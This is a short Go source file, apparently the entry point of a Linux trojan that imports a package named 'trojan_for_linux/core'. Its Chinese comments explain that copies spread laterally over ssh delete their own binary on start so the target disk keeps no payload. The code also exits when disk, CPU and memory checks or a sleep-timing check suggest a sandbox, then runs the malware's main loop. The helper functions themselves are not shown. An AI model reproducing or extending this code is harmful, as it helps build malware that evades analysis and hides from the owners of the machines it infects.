package main

import (
	"os"

	"trojan_for_linux/core"
)

// 主程序逻辑：环境检测后进入统一主循环。
func main() {
	// 横向叶子（ssh 投递落地）启动即自删：Linux 允许 unlink 运行中的可执行
	// 文件，删除后进程继续运行、目标磁盘不留载荷。普通载荷此调用为 no-op。
	core.SelfDeleteBinary()
	//运行条件检测
	if core.GetDiskInfo()+core.GetCPUInfo()+core.GetMemoryInfo() < 2 {
		os.Exit(0)
	}
	if core.TimeSleep() == 0 {
		os.Exit(0)
	}
	core.MainLoop()
}
